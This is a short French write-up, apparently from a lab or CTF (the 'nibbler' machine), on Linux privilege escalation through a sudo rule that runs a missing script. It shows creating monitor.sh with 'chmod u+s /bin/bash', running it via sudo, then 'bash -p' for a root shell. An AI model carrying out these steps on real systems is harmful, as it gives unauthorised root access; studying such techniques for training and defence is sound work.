---
icon: terminal
---

# Sudo (fichier introuvable) - Élévation de privilèges Linux

Nous découvrons une vulnérabilité liée à l'exécution de scripts avec des privilèges sudo.

<figure><img src="../../.gitbook/assets/image (2575).png" alt=""><figcaption></figcaption></figure>

Le fichier `monitor.sh` semble être introuvable, mais nous pouvons créer un script qui sera exécuté en tant que root. Nous commençons par créer les répertoires nécessaires :

```bash
cd /home/nibbler
mkdir personal
cd !$
mkdir stuff
cd !$
```

Nous y plaçons le fichier `monitor.sh` avec le contenu suivant :

```bash
chmod u+s /bin/bash
```

Nous exécutons ensuite le script avec les privilèges sudo :

```bash
sudo /home/nibbler/personal/stuff/monitor.sh
```

Cela permet de modifier les permissions de `/bin/bash` en lui ajoutant le bit SUID. Nous exécutons alors la commande suivante pour obtenir un shell avec des privilèges root :

```bash
bash -p
```

<figure><img src="../../.gitbook/assets/image (2576).png" alt=""><figcaption></figcaption></figure>
